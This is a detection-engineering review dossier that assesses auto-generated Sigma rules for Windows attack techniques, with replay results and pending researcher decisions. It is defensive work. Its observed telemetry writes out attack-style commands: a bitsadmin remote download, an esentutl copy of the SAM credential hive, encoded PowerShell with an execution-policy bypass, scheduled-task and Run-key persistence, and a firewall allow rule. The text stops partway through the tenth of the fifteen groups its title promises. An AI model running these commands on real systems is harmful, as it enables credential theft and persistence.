# FINAL-02 Researcher Review Dossiers (15 Distinct Rule Groups)

> Retrospective source-grounded semantic review. All classifications remain **PENDING_RESEARCHER_REVIEW**.

## G01 — `pub_01_otrf_bitsadmin_download` (process_creation)

- **Configurations Sharing Logic (5):** `D-A | D-G | M2_A | M3 | M2_B`
- **Original Security Ticket:** **BITSAdmin Remote File Transfer Execution** — Observed bitsadmin.exe transfer downloading remote script to Temp.
- **Authorized Observations:** `[{"evidence_id": "obs-pub01_gen_01", "normalized_fields": {"Image": "C:\\Windows\\System32\\bitsadmin.exe", "CommandLine": "bitsadmin.exe  /transfer /Download /priority Foreground https://raw.githubusercontent.com/redcanaryco/atomic-red-team/master/atomics/T1197/T1197.md C:\\Users\\wardog\\AppData\\Local\\Temp\\bitsadmin1_flag.ps1", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "ParentCommandLine": "\"C:\\windows\\system32\\cmd.exe\""}}]`
- **Behavioral Requirements:** `[["REQ_01", "GLOBAL_REQUIRED", "bitsadmin.exe"], ["REQ_02", "GLOBAL_REQUIRED", "transfer"]]`
- **Normalized DNF:** `process_creation|commandline|contains|transfer & process_creation|image|endswith|\bitsadmin.exe`

```yaml
title: BITSAdmin Remote File Transfer Execution
id: 2c528fc5-a9d4-50d9-867b-807ebdc412d5
status: experimental
description: Detect process_creation activity matching bitsadmin.exe and transfer.
author: CTI-Detection-Engineering-Pipeline
logsource:
  category: process_creation
  product: windows
detection:
  can_b78fde6c5f:
    CommandLine|contains: transfer
  can_be75247d75:
    Image|endswith: \bitsadmin.exe
  condition: can_b78fde6c5f and can_be75247d75
level: informational
```

- **Claim-by-Claim Assessment:** Actor=`SATISFIED`, Action=`SATISFIED`, Target=`PARTIALLY_SATISFIED`, Context=`NOT_SATISFIED`, Telemetry=`SATISFIED`, Boolean=`SATISFIED`, Grounding=`SATISFIED`, Objective=`SATISFIED`
- **Provisional Classification:** Behavioral Alignment = **`PARTIAL`**, Detection Scope = **`OVERLY_BROAD`**
- **Missing / Unsupported Behavioral Information:** Omits remote URL (http/https) and Temp/.ps1 destination context; matches any bitsadmin transfer.
- **Provenance by Configuration:**
  - `D-A`: selected FLAT=2, BOTH=0, GRAPH=0; compiled FLAT=2, BOTH=0, GRAPH=0
  - `D-G`: selected FLAT=1, BOTH=1, GRAPH=0; compiled FLAT=1, BOTH=1, GRAPH=0
  - `M2_A`: selected FLAT=2, BOTH=0, GRAPH=0; compiled FLAT=2, BOTH=0, GRAPH=0
  - `M3`: selected FLAT=1, BOTH=1, GRAPH=0; compiled FLAT=1, BOTH=1, GRAPH=0
  - `M2_B`: selected FLAT=2, BOTH=0, GRAPH=0; compiled FLAT=2, BOTH=0, GRAPH=0
- **Separate Replay Cross-Check:**
  - `D-A`: SIED TP=0 FP=0 TN=1 FN=0 | Benign FP=N/A/N/A (Broad rule had 0 FP in small SIED sample)
  - `D-G`: SIED TP=0 FP=0 TN=1 FN=0 | Benign FP=N/A/N/A (Broad rule had 0 FP in small SIED sample)
  - `M2_A`: SIED TP=0 FP=0 TN=1 FN=0 | Benign FP=N/A/N/A (Broad rule had 0 FP in small SIED sample)
  - `M3`: SIED TP=0 FP=0 TN=1 FN=0 | Benign FP=N/A/N/A (Broad rule had 0 FP in small SIED sample)
  - `M2_B`: SIED TP=0 FP=0 TN=1 FN=0 | Benign FP=N/A/N/A (Broad rule had 0 FP in small SIED sample)
- **Researcher Decision:** `[ ] ACCEPT  [ ] REJECT  [ ] REVISE` (`PENDING_RESEARCHER_REVIEW`)

## G02 — `pub_02_otrf_netsh_firewall` (process_creation)

- **Configurations Sharing Logic (2):** `D-A | D-G`
- **Original Security Ticket:** **Netsh AdvFirewall Port Rule Modification** — Observed netsh.exe modifying Windows Defender Firewall rules for port 450.
- **Authorized Observations:** `[{"evidence_id": "obs-pub02_gen_01", "normalized_fields": {"Image": "C:\\Windows\\System32\\netsh.exe", "CommandLine": "netsh  advfirewall firewall add rule name=\"atomic testing\" action=allow dir=in protocol=TCP localport=450", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "ParentCommandLine": "\"C:\\windows\\system32\\cmd.exe\""}}]`
- **Behavioral Requirements:** `[["REQ_01", "GLOBAL_REQUIRED", "netsh.exe"], ["REQ_02", "GLOBAL_REQUIRED", "firewall"]]`
- **Normalized DNF:** `process_creation|commandline|contains|advfirewall firewall & process_creation|image|endswith|\netsh.exe`

```yaml
title: Netsh AdvFirewall Port Rule Modification
id: 7490955d-ba5c-5d4e-9cd4-576bfc0bf7cb
status: experimental
description: Detect process_creation activity matching netsh.exe and advfirewall firewall.
author: CTI-Detection-Engineering-Pipeline
logsource:
  category: process_creation
  product: windows
detection:
  can_4e532b74bb:
    CommandLine|contains: advfirewall firewall
  can_847b99b275:
    Image|endswith: \netsh.exe
  condition: can_4e532b74bb and can_847b99b275
level: informational
```

- **Claim-by-Claim Assessment:** Actor=`SATISFIED`, Action=`PARTIALLY_SATISFIED`, Target=`PARTIALLY_SATISFIED`, Context=`NOT_SATISFIED`, Telemetry=`SATISFIED`, Boolean=`SATISFIED`, Grounding=`SATISFIED`, Objective=`SATISFIED`
- **Provisional Classification:** Behavioral Alignment = **`PARTIAL`**, Detection Scope = **`OVERLY_BROAD`**
- **Missing / Unsupported Behavioral Information:** Omits rule modification verb (add/allow) and port 450 qualifier; matches read-only advfirewall firewall queries.
- **Provenance by Configuration:**
  - `D-A`: selected FLAT=2, BOTH=0, GRAPH=0; compiled FLAT=2, BOTH=0, GRAPH=0
  - `D-G`: selected FLAT=1, BOTH=1, GRAPH=0; compiled FLAT=1, BOTH=1, GRAPH=0
- **Separate Replay Cross-Check:**
  - `D-A`: SIED TP=0 FP=0 TN=1 FN=0 | Benign FP=N/A/N/A (Broad rule had 0 FP in small SIED sample)
  - `D-G`: SIED TP=0 FP=0 TN=1 FN=0 | Benign FP=N/A/N/A (Broad rule had 0 FP in small SIED sample)
- **Researcher Decision:** `[ ] ACCEPT  [ ] REJECT  [ ] REVISE` (`PENDING_RESEARCHER_REVIEW`)

## G03 — `pub_02_otrf_netsh_firewall` (process_creation)

- **Configurations Sharing Logic (3):** `M2_A | M3 | M2_B`
- **Original Security Ticket:** **Netsh AdvFirewall Port Rule Modification** — Observed netsh.exe modifying Windows Defender Firewall rules for port 450.
- **Authorized Observations:** `[{"evidence_id": "obs-pub02_gen_01", "normalized_fields": {"Image": "C:\\Windows\\System32\\netsh.exe", "CommandLine": "netsh  advfirewall firewall add rule name=\"atomic testing\" action=allow dir=in protocol=TCP localport=450", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "ParentCommandLine": "\"C:\\windows\\system32\\cmd.exe\""}}]`
- **Behavioral Requirements:** `[["REQ_01", "GLOBAL_REQUIRED", "netsh.exe"], ["REQ_02", "GLOBAL_REQUIRED", "firewall"]]`
- **Normalized DNF:** `process_creation|commandline|contains|advfirewall firewall & process_creation|image|endswith|\netsh.exe OR process_creation|commandline|contains|firewall & process_creation|image|endswith|\netsh.exe OR process_creation|commandline|contains|firewall add & process_creation|image|endswith|\netsh.exe`

```yaml
title: Netsh AdvFirewall Port Rule Modification
id: 0c88d9a4-fde1-584d-9f4d-594bf45715ac
status: experimental
description: Detect execution of netsh.exe with command line containing firewall
author: CTI-Detection-Engineering-Pipeline
logsource:
  category: process_creation
  product: windows
detection:
  can_4e532b74bb:
    CommandLine|contains: advfirewall firewall
  can_847b99b275:
    Image|endswith: \netsh.exe
  can_edfe2061cd:
    CommandLine|contains: firewall
  can_f7e7898b78:
    CommandLine|contains: firewall add
  condition: (can_4e532b74bb and can_847b99b275) or (can_847b99b275 and can_f7e7898b78)
    or (can_847b99b275 and can_edfe2061cd)
level: informational
```

- **Claim-by-Claim Assessment:** Actor=`SATISFIED`, Action=`PARTIALLY_SATISFIED`, Target=`PARTIALLY_SATISFIED`, Context=`NOT_SATISFIED`, Telemetry=`SATISFIED`, Boolean=`PARTIALLY_SATISFIED`, Grounding=`SATISFIED`, Objective=`SATISFIED`
- **Provisional Classification:** Behavioral Alignment = **`PARTIAL`**, Detection Scope = **`OVERLY_BROAD`**
- **Missing / Unsupported Behavioral Information:** Redundant OR branches collapse logically to (netsh.exe AND 'firewall'), broadening past advfirewall and omitting add/port 450.
- **Provenance by Configuration:**
  - `M2_A`: selected FLAT=4, BOTH=0, GRAPH=0; compiled FLAT=4, BOTH=0, GRAPH=0
  - `M3`: selected FLAT=2, BOTH=2, GRAPH=0; compiled FLAT=2, BOTH=2, GRAPH=0
  - `M2_B`: selected FLAT=4, BOTH=0, GRAPH=0; compiled FLAT=4, BOTH=0, GRAPH=0
- **Separate Replay Cross-Check:**
  - `M2_A`: SIED TP=0 FP=0 TN=1 FN=0 | Benign FP=N/A/N/A (Broad rule had 0 FP in small SIED sample)
  - `M3`: SIED TP=0 FP=0 TN=1 FN=0 | Benign FP=N/A/N/A (Broad rule had 0 FP in small SIED sample)
  - `M2_B`: SIED TP=0 FP=0 TN=1 FN=0 | Benign FP=N/A/N/A (Broad rule had 0 FP in small SIED sample)
- **Researcher Decision:** `[ ] ACCEPT  [ ] REJECT  [ ] REVISE` (`PENDING_RESEARCHER_REVIEW`)

## G04 — `pub_03_otrf_esentutl_sam_copy` (process_creation)

- **Configurations Sharing Logic (2):** `D-A | D-G`
- **Original Security Ticket:** **Esentutl VSS SAM Hive Copy** — Observed esentutl.exe copying SAM hive from VSS shadow copy.
- **Authorized Observations:** `[{"evidence_id": "obs-pub03_gen_01", "normalized_fields": {"Image": "C:\\Windows\\System32\\esentutl.exe", "CommandLine": "esentutl.exe  /y /vss C:\\windows/system32/config/SAM /d C:\\ProgramData\\SAM", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "ParentCommandLine": "\"C:\\windows\\system32\\cmd.exe\""}}]`
- **Behavioral Requirements:** `[["REQ_01", "GLOBAL_REQUIRED", "esentutl.exe"]]`
- **Normalized DNF:** `process_creation|commandline|contains|/d & process_creation|image|endswith|\esentutl.exe`

```yaml
title: Esentutl VSS SAM Hive Copy
id: ed1065e0-46f9-59d9-9011-4b27f8942d0d
status: experimental
description: Detect process_creation activity matching esentutl.exe and /d.
author: CTI-Detection-Engineering-Pipeline
logsource:
  category: process_creation
  product: windows
detection:
  can_2a7e6f425f:
    CommandLine|contains: /d
  can_55a1c466b8:
    Image|endswith: \esentutl.exe
  condition: can_2a7e6f425f and can_55a1c466b8
level: informational
```

- **Claim-by-Claim Assessment:** Actor=`SATISFIED`, Action=`PARTIALLY_SATISFIED`, Target=`NOT_SATISFIED`, Context=`NOT_SATISFIED`, Telemetry=`SATISFIED`, Boolean=`SATISFIED`, Grounding=`SATISFIED`, Objective=`SATISFIED`
- **Provisional Classification:** Behavioral Alignment = **`PARTIAL`**, Detection Scope = **`OVERLY_BROAD`**
- **Missing / Unsupported Behavioral Information:** Omits /vss, /y, and SAM hive target; matches any esentutl /d invocation.
- **Provenance by Configuration:**
  - `D-A`: selected FLAT=2, BOTH=0, GRAPH=0; compiled FLAT=2, BOTH=0, GRAPH=0
  - `D-G`: selected FLAT=2, BOTH=0, GRAPH=0; compiled FLAT=2, BOTH=0, GRAPH=0
- **Separate Replay Cross-Check:**
  - `D-A`: SIED TP=0 FP=0 TN=0 FN=0 | Benign FP=N/A/N/A (Broad rule had 0 FP in small SIED sample)
  - `D-G`: SIED TP=0 FP=0 TN=0 FN=0 | Benign FP=N/A/N/A (Broad rule had 0 FP in small SIED sample)
- **Researcher Decision:** `[ ] ACCEPT  [ ] REJECT  [ ] REVISE` (`PENDING_RESEARCHER_REVIEW`)

## G05 — `pub_03_otrf_esentutl_sam_copy` (process_creation)

- **Configurations Sharing Logic (1):** `M3`
- **Original Security Ticket:** **Esentutl VSS SAM Hive Copy** — Observed esentutl.exe copying SAM hive from VSS shadow copy.
- **Authorized Observations:** `[{"evidence_id": "obs-pub03_gen_01", "normalized_fields": {"Image": "C:\\Windows\\System32\\esentutl.exe", "CommandLine": "esentutl.exe  /y /vss C:\\windows/system32/config/SAM /d C:\\ProgramData\\SAM", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "ParentCommandLine": "\"C:\\windows\\system32\\cmd.exe\""}}]`
- **Behavioral Requirements:** `[["REQ_01", "GLOBAL_REQUIRED", "esentutl.exe"]]`
- **Normalized DNF:** `process_creation|commandline|contains|/d & process_creation|image|endswith|\esentutl.exe OR process_creation|commandline|contains|/y & process_creation|image|endswith|\esentutl.exe`

```yaml
title: Esentutl VSS SAM Hive Copy
id: 42f92e56-d839-5089-a4a4-7f63ba3aea99
status: experimental
description: Detect execution of esentutl.exe with /d or /y command-line arguments.
author: CTI-Detection-Engineering-Pipeline
logsource:
  category: process_creation
  product: windows
detection:
  can_2a7e6f425f:
    CommandLine|contains: /d
  can_55a1c466b8:
    Image|endswith: \esentutl.exe
  can_bb2acf2a42:
    CommandLine|contains: /y
  condition: (can_2a7e6f425f and can_55a1c466b8) or (can_55a1c466b8 and can_bb2acf2a42)
level: informational
```

- **Claim-by-Claim Assessment:** Actor=`SATISFIED`, Action=`SATISFIED`, Target=`NOT_SATISFIED`, Context=`NOT_SATISFIED`, Telemetry=`SATISFIED`, Boolean=`SATISFIED`, Grounding=`SATISFIED`, Objective=`SATISFIED`
- **Provisional Classification:** Behavioral Alignment = **`PARTIAL`**, Detection Scope = **`OVERLY_BROAD`**
- **Missing / Unsupported Behavioral Information:** Expands valid /d or /y alternatives, but still omits /vss and SAM hive target.
- **Provenance by Configuration:**
  - `M3`: selected FLAT=3, BOTH=0, GRAPH=0; compiled FLAT=3, BOTH=0, GRAPH=0
- **Separate Replay Cross-Check:**
  - `M3`: SIED TP=0 FP=0 TN=0 FN=0 | Benign FP=N/A/N/A (Broad rule had 0 FP in small SIED sample)
- **Researcher Decision:** `[ ] ACCEPT  [ ] REJECT  [ ] REVISE` (`PENDING_RESEARCHER_REVIEW`)

## G06 — `pub_05_splunk_schtasks` (process_creation)

- **Configurations Sharing Logic (5):** `D-A | D-G | M2_A | M3 | M2_B`
- **Original Security Ticket:** **Schtasks Persistence Creation Variants** — Observed schtasks.exe /Create configuring scheduled task persistence.
- **Authorized Observations:** `[{"evidence_id": "obs-pub05_gen_01", "normalized_fields": {"Image": "C:\\Windows\\System32\\schtasks.exe", "CommandLine": "\"C:\\Windows\\System32\\schtasks.exe\"  /Create /F /TN \"Disk Diag\" /TR \"explorer.exe C:\\Users\\Public\\Weber0.js\" /SC Minute /MO 6", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "ParentCommandLine": "\"C:\\Windows\\system32\\cmd.exe\""}}]`
- **Behavioral Requirements:** `[["REQ_01", "GLOBAL_REQUIRED", "schtasks.exe"], ["REQ_02", "GLOBAL_REQUIRED", "/Create"]]`
- **Normalized DNF:** `process_creation|commandline|contains|/create & process_creation|image|endswith|\schtasks.exe`

```yaml
title: Schtasks Persistence Creation Variants
id: d112cb8b-f76c-51e1-a084-3f16ec0901c9
status: experimental
description: Detect process_creation activity matching schtasks.exe and /create.
author: CTI-Detection-Engineering-Pipeline
logsource:
  category: process_creation
  product: windows
detection:
  can_b44e249b5e:
    Image|endswith: \schtasks.exe
  can_e4578c858a:
    CommandLine|contains: /create
  condition: can_b44e249b5e and can_e4578c858a
level: informational
```

- **Claim-by-Claim Assessment:** Actor=`SATISFIED`, Action=`SATISFIED`, Target=`PARTIALLY_SATISFIED`, Context=`NOT_APPLICABLE`, Telemetry=`SATISFIED`, Boolean=`SATISFIED`, Grounding=`SATISFIED`, Objective=`SATISFIED`
- **Provisional Classification:** Behavioral Alignment = **`PARTIAL`**, Detection Scope = **`OVERLY_BROAD`**
- **Missing / Unsupported Behavioral Information:** Malicious persistence intent cannot be distinguished from benign schtasks /Create without task-payload context.
- **Provenance by Configuration:**
  - `D-A`: selected FLAT=2, BOTH=0, GRAPH=0; compiled FLAT=2, BOTH=0, GRAPH=0
  - `D-G`: selected FLAT=2, BOTH=0, GRAPH=0; compiled FLAT=2, BOTH=0, GRAPH=0
  - `M2_A`: selected FLAT=2, BOTH=0, GRAPH=0; compiled FLAT=2, BOTH=0, GRAPH=0
  - `M3`: selected FLAT=2, BOTH=0, GRAPH=0; compiled FLAT=2, BOTH=0, GRAPH=0
  - `M2_B`: selected FLAT=2, BOTH=0, GRAPH=0; compiled FLAT=2, BOTH=0, GRAPH=0
- **Separate Replay Cross-Check:**
  - `D-A`: SIED TP=1 FP=0 TN=2 FN=0 | Benign FP=2/2 (Broad scope aligns with benign/SIED FPs)
  - `D-G`: SIED TP=1 FP=0 TN=2 FN=0 | Benign FP=2/2 (Broad scope aligns with benign/SIED FPs)
  - `M2_A`: SIED TP=1 FP=0 TN=2 FN=0 | Benign FP=2/2 (Broad scope aligns with benign/SIED FPs)
  - `M3`: SIED TP=1 FP=0 TN=2 FN=0 | Benign FP=2/2 (Broad scope aligns with benign/SIED FPs)
  - `M2_B`: SIED TP=1 FP=0 TN=2 FN=0 | Benign FP=2/2 (Broad scope aligns with benign/SIED FPs)
- **Researcher Decision:** `[ ] ACCEPT  [ ] REJECT  [ ] REVISE` (`PENDING_RESEARCHER_REVIEW`)

## G07 — `pub_06_otrf_registry_run_key` (registry_event)

- **Configurations Sharing Logic (5):** `D-A | D-G | M2_A | M3 | M2_B`
- **Original Security Ticket:** **Registry Run Key Persistence via PowerShell** — Observed powershell.exe setting HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\Updater.
- **Authorized Observations:** `[{"evidence_id": "obs-pub06_gen_01", "normalized_fields": {"Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "TargetObject": "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater"}}]`
- **Behavioral Requirements:** `[["REQ_01", "GLOBAL_REQUIRED", "powershell.exe"], ["REQ_02", "GLOBAL_REQUIRED", "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater"]]`
- **Normalized DNF:** `registry_event|image|endswith|\powershell.exe & registry_event|targetobject|contains|\currentversion\run`

```yaml
title: Registry Run Key Persistence via PowerShell
id: 86b74611-ba96-5e50-bc0d-e09f62320260
status: experimental
description: Detect registry_event activity matching powershell.exe and \CurrentVersion\Run.
author: CTI-Detection-Engineering-Pipeline
logsource:
  category: registry_event
  product: windows
detection:
  can_15e27e260b:
    TargetObject|contains: \CurrentVersion\Run
  can_dbf582069a:
    Image|endswith: \powershell.exe
  condition: can_15e27e260b and can_dbf582069a
level: informational
```

- **Claim-by-Claim Assessment:** Actor=`SATISFIED`, Action=`SATISFIED`, Target=`PARTIALLY_SATISFIED`, Context=`PARTIALLY_SATISFIED`, Telemetry=`SATISFIED`, Boolean=`SATISFIED`, Grounding=`SATISFIED`, Objective=`SATISFIED`
- **Provisional Classification:** Behavioral Alignment = **`PARTIAL`**, Detection Scope = **`OVERLY_BROAD`**
- **Missing / Unsupported Behavioral Information:** Parent-path prefix (\currentversion\run) omits HKLM hive and \Updater value name.
- **Provenance by Configuration:**
  - `D-A`: selected FLAT=2, BOTH=0, GRAPH=0; compiled FLAT=2, BOTH=0, GRAPH=0
  - `D-G`: selected FLAT=1, BOTH=1, GRAPH=0; compiled FLAT=1, BOTH=1, GRAPH=0
  - `M2_A`: selected FLAT=2, BOTH=0, GRAPH=0; compiled FLAT=2, BOTH=0, GRAPH=0
  - `M3`: selected FLAT=1, BOTH=1, GRAPH=0; compiled FLAT=1, BOTH=1, GRAPH=0
  - `M2_B`: selected FLAT=2, BOTH=0, GRAPH=0; compiled FLAT=2, BOTH=0, GRAPH=0
- **Separate Replay Cross-Check:**
  - `D-A`: SIED TP=0 FP=0 TN=2 FN=0 | Benign FP=N/A/N/A (Broad rule had 0 FP in small SIED sample)
  - `D-G`: SIED TP=0 FP=0 TN=2 FN=0 | Benign FP=N/A/N/A (Broad rule had 0 FP in small SIED sample)
  - `M2_A`: SIED TP=0 FP=0 TN=2 FN=0 | Benign FP=N/A/N/A (Broad rule had 0 FP in small SIED sample)
  - `M3`: SIED TP=0 FP=0 TN=2 FN=0 | Benign FP=N/A/N/A (Broad rule had 0 FP in small SIED sample)
  - `M2_B`: SIED TP=0 FP=0 TN=2 FN=0 | Benign FP=N/A/N/A (Broad rule had 0 FP in small SIED sample)
- **Researcher Decision:** `[ ] ACCEPT  [ ] REJECT  [ ] REVISE` (`PENDING_RESEARCHER_REVIEW`)

## G08 — `pub_07_splunk_encoded_powershell` (process_creation)

- **Configurations Sharing Logic (5):** `D-A | D-G | M2_A | M3 | M2_B`
- **Original Security Ticket:** **Encoded PowerShell Execution with Bypass Flag** — Observed powershell.exe invoked with -Exec bypass -enc base64 command.
- **Authorized Observations:** `[{"evidence_id": "obs-pub07_gen_01", "normalized_fields": {"Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "CommandLine": "powershell.exe  -Exec bypass -enc VwByAGkAdABlAC0ASABvAHMAdAAgACIASABlAGwAbABvACAAVwBvAHIAbABkACIA", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "ParentCommandLine": "\"C:\\Windows\\system32\\cmd.exe\""}}]`
- **Behavioral Requirements:** `[["REQ_01", "GLOBAL_REQUIRED", "powershell.exe"], ["REQ_02", "GLOBAL_REQUIRED", "-Exec"], ["REQ_03", "GLOBAL_REQUIRED", "-enc"], ["REQ_04", "GLOBAL_REQUIRED", "bypass"]]`
- **Normalized DNF:** `process_creation|commandline|contains|-enc & process_creation|commandline|contains|-exec & process_creation|commandline|contains|exec bypass & process_creation|image|endswith|\powershell.exe`

```yaml
title: Encoded PowerShell Execution with Bypass Flag
id: 23a6d66e-d19e-545d-aab4-b3f5590f6568
status: experimental
description: Detect process_creation activity matching powershell.exe and -exec and
  -enc and exec bypass.
author: CTI-Detection-Engineering-Pipeline
logsource:
  category: process_creation
  product: windows
detection:
  can_04f2fd0a54:
    CommandLine|contains: exec bypass
  can_96d6577a3e:
    CommandLine|contains: -exec
  can_aeb0712a69:
    Image|endswith: \powershell.exe
  can_ebeacd30fb:
    CommandLine|contains: -enc
  condition: can_04f2fd0a54 and can_96d6577a3e and can_aeb0712a69 and can_ebeacd30fb
level: informational
```

- **Claim-by-Claim Assessment:** Actor=`SATISFIED`, Action=`SATISFIED`, Target=`SATISFIED`, Context=`SATISFIED`, Telemetry=`SATISFIED`, Boolean=`SATISFIED`, Grounding=`SATISFIED`, Objective=`SATISFIED`
- **Provisional Classification:** Behavioral Alignment = **`FULL`**, Detection Scope = **`APPROPRIATE`**
- **Missing / Unsupported Behavioral Information:** None for observed ticket flags (minor redundancy between -exec and exec bypass; misses -EncodedCommand variants if generalized).
- **Provenance by Configuration:**
  - `D-A`: selected FLAT=4, BOTH=0, GRAPH=0; compiled FLAT=4, BOTH=0, GRAPH=0
  - `D-G`: selected FLAT=3, BOTH=1, GRAPH=0; compiled FLAT=3, BOTH=1, GRAPH=0
  - `M2_A`: selected FLAT=4, BOTH=0, GRAPH=0; compiled FLAT=4, BOTH=0, GRAPH=0
  - `M3`: selected FLAT=3, BOTH=1, GRAPH=0; compiled FLAT=3, BOTH=1, GRAPH=0
  - `M2_B`: selected FLAT=4, BOTH=0, GRAPH=0; compiled FLAT=4, BOTH=0, GRAPH=0
- **Separate Replay Cross-Check:**
  - `D-A`: SIED TP=0 FP=0 TN=3 FN=0 | Benign FP=N/A/N/A (Full/Appropriate aligns with TP/TN)
  - `D-G`: SIED TP=0 FP=0 TN=3 FN=0 | Benign FP=N/A/N/A (Full/Appropriate aligns with TP/TN)
  - `M2_A`: SIED TP=0 FP=0 TN=3 FN=0 | Benign FP=N/A/N/A (Full/Appropriate aligns with TP/TN)
  - `M3`: SIED TP=0 FP=0 TN=3 FN=0 | Benign FP=N/A/N/A (Full/Appropriate aligns with TP/TN)
  - `M2_B`: SIED TP=0 FP=0 TN=3 FN=0 | Benign FP=N/A/N/A (Full/Appropriate aligns with TP/TN)
- **Researcher Decision:** `[ ] ACCEPT  [ ] REJECT  [ ] REVISE` (`PENDING_RESEARCHER_REVIEW`)

## G09 — `pub_08_splunk_rundll32_temp_dll` (process_creation)

- **Configurations Sharing Logic (4):** `D-A | D-G | M3 | M2_B`
- **Original Security Ticket:** **Rundll32 Executing DLL from User Temp Directory** — Observed rundll32.exe loading tmp12345.dll from AppData\Local\Temp.
- **Authorized Observations:** `[{"evidence_id": "obs-pub08_gen_01", "normalized_fields": {"Image": "C:\\Windows\\System32\\rundll32.exe", "CommandLine": "rundll32.exe  C:\\Users\\ADMINI~1\\AppData\\Local\\Temp\\tmp12345.dll,MessageBoxThread", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "ParentCommandLine": "\"cmd.exe\" /s /k pushd \"C:\\Temp\\test\""}}]`
- **Behavioral Requirements:** `[["REQ_01", "GLOBAL_REQUIRED", "rundll32.exe"], ["REQ_02", "GLOBAL_REQUIRED", ".dll"]]`
- **Normalized DNF:** `process_creation|commandline|contains|.dll & process_creation|image|endswith|\rundll32.exe`

```yaml
title: Rundll32 Executing DLL from User Temp Directory
id: bf9c8590-a8bc-5155-bcd2-b50e0de9bfc7
status: experimental
description: Detect process_creation activity matching rundll32.exe and .dll.
author: CTI-Detection-Engineering-Pipeline
logsource:
  category: process_creation
  product: windows
detection:
  can_6e14813104:
    CommandLine|contains: .dll
  can_c146a4d727:
    Image|endswith: \rundll32.exe
  condition: can_6e14813104 and can_c146a4d727
level: informational
```

- **Claim-by-Claim Assessment:** Actor=`SATISFIED`, Action=`SATISFIED`, Target=`PARTIALLY_SATISFIED`, Context=`NOT_SATISFIED`, Telemetry=`SATISFIED`, Boolean=`SATISFIED`, Grounding=`SATISFIED`, Objective=`SATISFIED`
- **Provisional Classification:** Behavioral Alignment = **`PARTIAL`**, Detection Scope = **`OVERLY_BROAD`**
- **Missing / Unsupported Behavioral Information:** Omits AppData\Local\Temp directory qualifier; matches any rundll32.exe .dll execution.
- **Provenance by Configuration:**
  - `D-A`: selected FLAT=2, BOTH=0, GRAPH=0; compiled FLAT=2, BOTH=0, GRAPH=0
  - `D-G`: selected FLAT=1, BOTH=1, GRAPH=0; compiled FLAT=1, BOTH=1, GRAPH=0
  - `M3`: selected FLAT=1, BOTH=1, GRAPH=0; compiled FLAT=1, BOTH=1, GRAPH=0
  - `M2_B`: selected FLAT=2, BOTH=0, GRAPH=0; compiled FLAT=2, BOTH=0, GRAPH=0
- **Separate Replay Cross-Check:**
  - `D-A`: SIED TP=1 FP=0 TN=0 FN=0 | Benign FP=N/A/N/A (Broad rule had 0 FP in small SIED sample)
  - `D-G`: SIED TP=1 FP=0 TN=0 FN=0 | Benign FP=N/A/N/A (Broad rule had 0 FP in small SIED sample)
  - `M3`: SIED TP=1 FP=0 TN=0 FN=0 | Benign FP=N/A/N/A (Broad rule had 0 FP in small SIED sample)
  - `M2_B`: SIED TP=1 FP=0 TN=0 FN=0 | Benign FP=N/A/N/A (Broad rule had 0 FP in small SIED sample)
- **Researcher Decision:** `[ ] ACCEPT  [ ] REJECT  [ ] REVISE` (`PENDING_RESEARCHER_REVIEW`)

## G10 — `syn_01_certutil_decode` (process_creation)

- **Configurations Sharing Logic (4):** `D-A | D-G | M2_A | M3`
- **Original Security Ticket:** **Certutil Base64 Payload Decoding** — Inert synthetic scenario: certutil.exe used to decode an encoded payload on disk.
- **Authorized Observations:** `[{"evidence_id": "obs-syn01_gen_01", "normalized_fields": {"Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil.exe -decode C:\\Temp\\payload.b64 C:\\Temp\\payload.bin"}}, {"evidence_id": "obs-syn01_gen_02", "normalized_fields": {"Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil.exe -decode C:\\Users\\Public\\stage.txt C:\\Users\\Public\\stage.dll"}}]`
- **Behavioral Requirements:** `[["REQ_01", "GLOBAL_REQUIRED", "certutil.exe"], ["REQ_02", "GLOBAL_REQUIRED", "decode"]]`
- **Normalized DNF:** `process_creation|commandline|contains|-decode & process_creation|image|endswith|\certutil.exe`

```yaml
title: Certutil Base64 Payload Decoding
id: 0cddbbc8-8e2a-5269-97be-1a2b3b674183
status: experimental
description: Detect process_creation activity matching certutil.exe and -decode.
author: CTI-Detection-Engineering-Pipeline
logsource:
  category: process_creation
  product: windows
detection:
  can_343e1f5752:
    CommandLine|contains: -decode
  can_6c5dfd8356:
    Image|endswith: \certutil.exe
  can_ba84be8d6f:
    CommandLine|contains: -decode
  can_bc8778696e:
    Image|endswith: \certutil.exe
  condition: (can_343e1f5752 and can_6c5dfd8356) or (can_ba84be8d6f and can_bc8778696e)
level: informational
```

- **Claim-by-Claim Assessment:** Actor=`SATISFIED`, Action=`SATISFIED`, Target=`SATISFIED`, Context=`SATISFIED`, Telemetry=`SATISFIED`, Boolean=`SATISFIED`, Grounding=`SATISFIED`, Objective=`SATISFIED`
- **Provisional Classification:** Behavioral Alignment = **`FULL`**, Detection Scope = **`APPROPRIATE`**
- **Missing / Unsupported Behavioral Information:** None in observable CLI behavior (note benign certutil -decode usage is indistinguishable without payload inspection).
- **Provenance by Configuration:**
  - `D-A`: selected FLAT=4, BOTH=0, GRAPH=0; compiled FLAT=4, BOTH=0, GRAPH=0
  - `D-G`: selected FLAT=2, BOTH=2, GRAPH=0; compiled FLAT=2, BOTH=2, GRAPH=0
  - `M2_A`: selected FLAT=4, BOTH=0, GRAPH=0; compiled FLAT=4, BOTH=0, GRAPH=0
  - `M3`: selected FLAT=1, BOTH=1, GRAPH=0; compiled FLAT=1, BOTH=1, GRAPH=0
- **Separate Replay Cross-Check:**
  - `D-A`: SIED TP=3 FP=0 TN=2 FN=0 | Benign FP=1/3 (Full/Appropriate aligns with TP/TN)
